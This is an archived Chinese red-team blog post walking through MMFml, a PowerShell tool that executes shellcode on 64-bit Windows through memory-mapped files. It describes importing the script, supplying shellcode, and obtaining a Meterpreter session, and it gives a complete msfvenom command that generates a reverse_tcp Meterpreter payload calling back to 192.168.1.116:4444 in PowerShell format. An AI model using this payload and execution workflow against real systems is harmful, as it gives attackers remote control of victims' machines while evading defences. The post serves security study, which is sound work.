---
title: mmfml
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/mmfml.html
published_at: '2018-08-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- windows
- ATT&CK
summary: <https://github.com/prnd432/MMFml> 看完以上视频之后。须知：Powershell代码需要PS v5 +才能运行。Powershell代码目前仅适用于64位系统。 1.他默认的shellcode，则为msf生成的计算器的shellcode。
  2.首先将ps1 导入到powershell中...
license: 版权归原作者所有
content_hash: sha256:3b7d614cbc5c3477c406883b0832b8e6b7606707eb2f135267f2d7fe1fa7c9b3
---

> **原文标题**：mmfml
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/mmfml.html>
> **发布日期**：2018-08-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/76A9394C6B6A9593D483C8ECD240467A.jpg)

## 视频演示：

<https://github.com/prnd432/MMFml>

看完以上视频之后。须知：Powershell代码需要PS v5 +才能运行。Powershell代码目前仅适用于64位系统。

1.他默认的shellcode，则为msf生成的计算器的shellcode。

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1535561513979.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1535561551588.jpg)

2.首先将ps1 导入到powershell中。再使用模块，亦可使用模块去指定shellcode

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1535561679137.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1535561704322.jpg)

最终得到meterprerter回话。

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1535561742555.jpg)

其中的PAYLOAD shellcode 前面几个参数是去指定64位，因为powershell代码只能用64位 再加上-b 去掉00字符，-f指定格式powershell。

```stylus
msfvenom -a x64 --platform Windows -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.116 LPORT=4444  -b '\x00' -f powershell
```

真香！Skr~~~
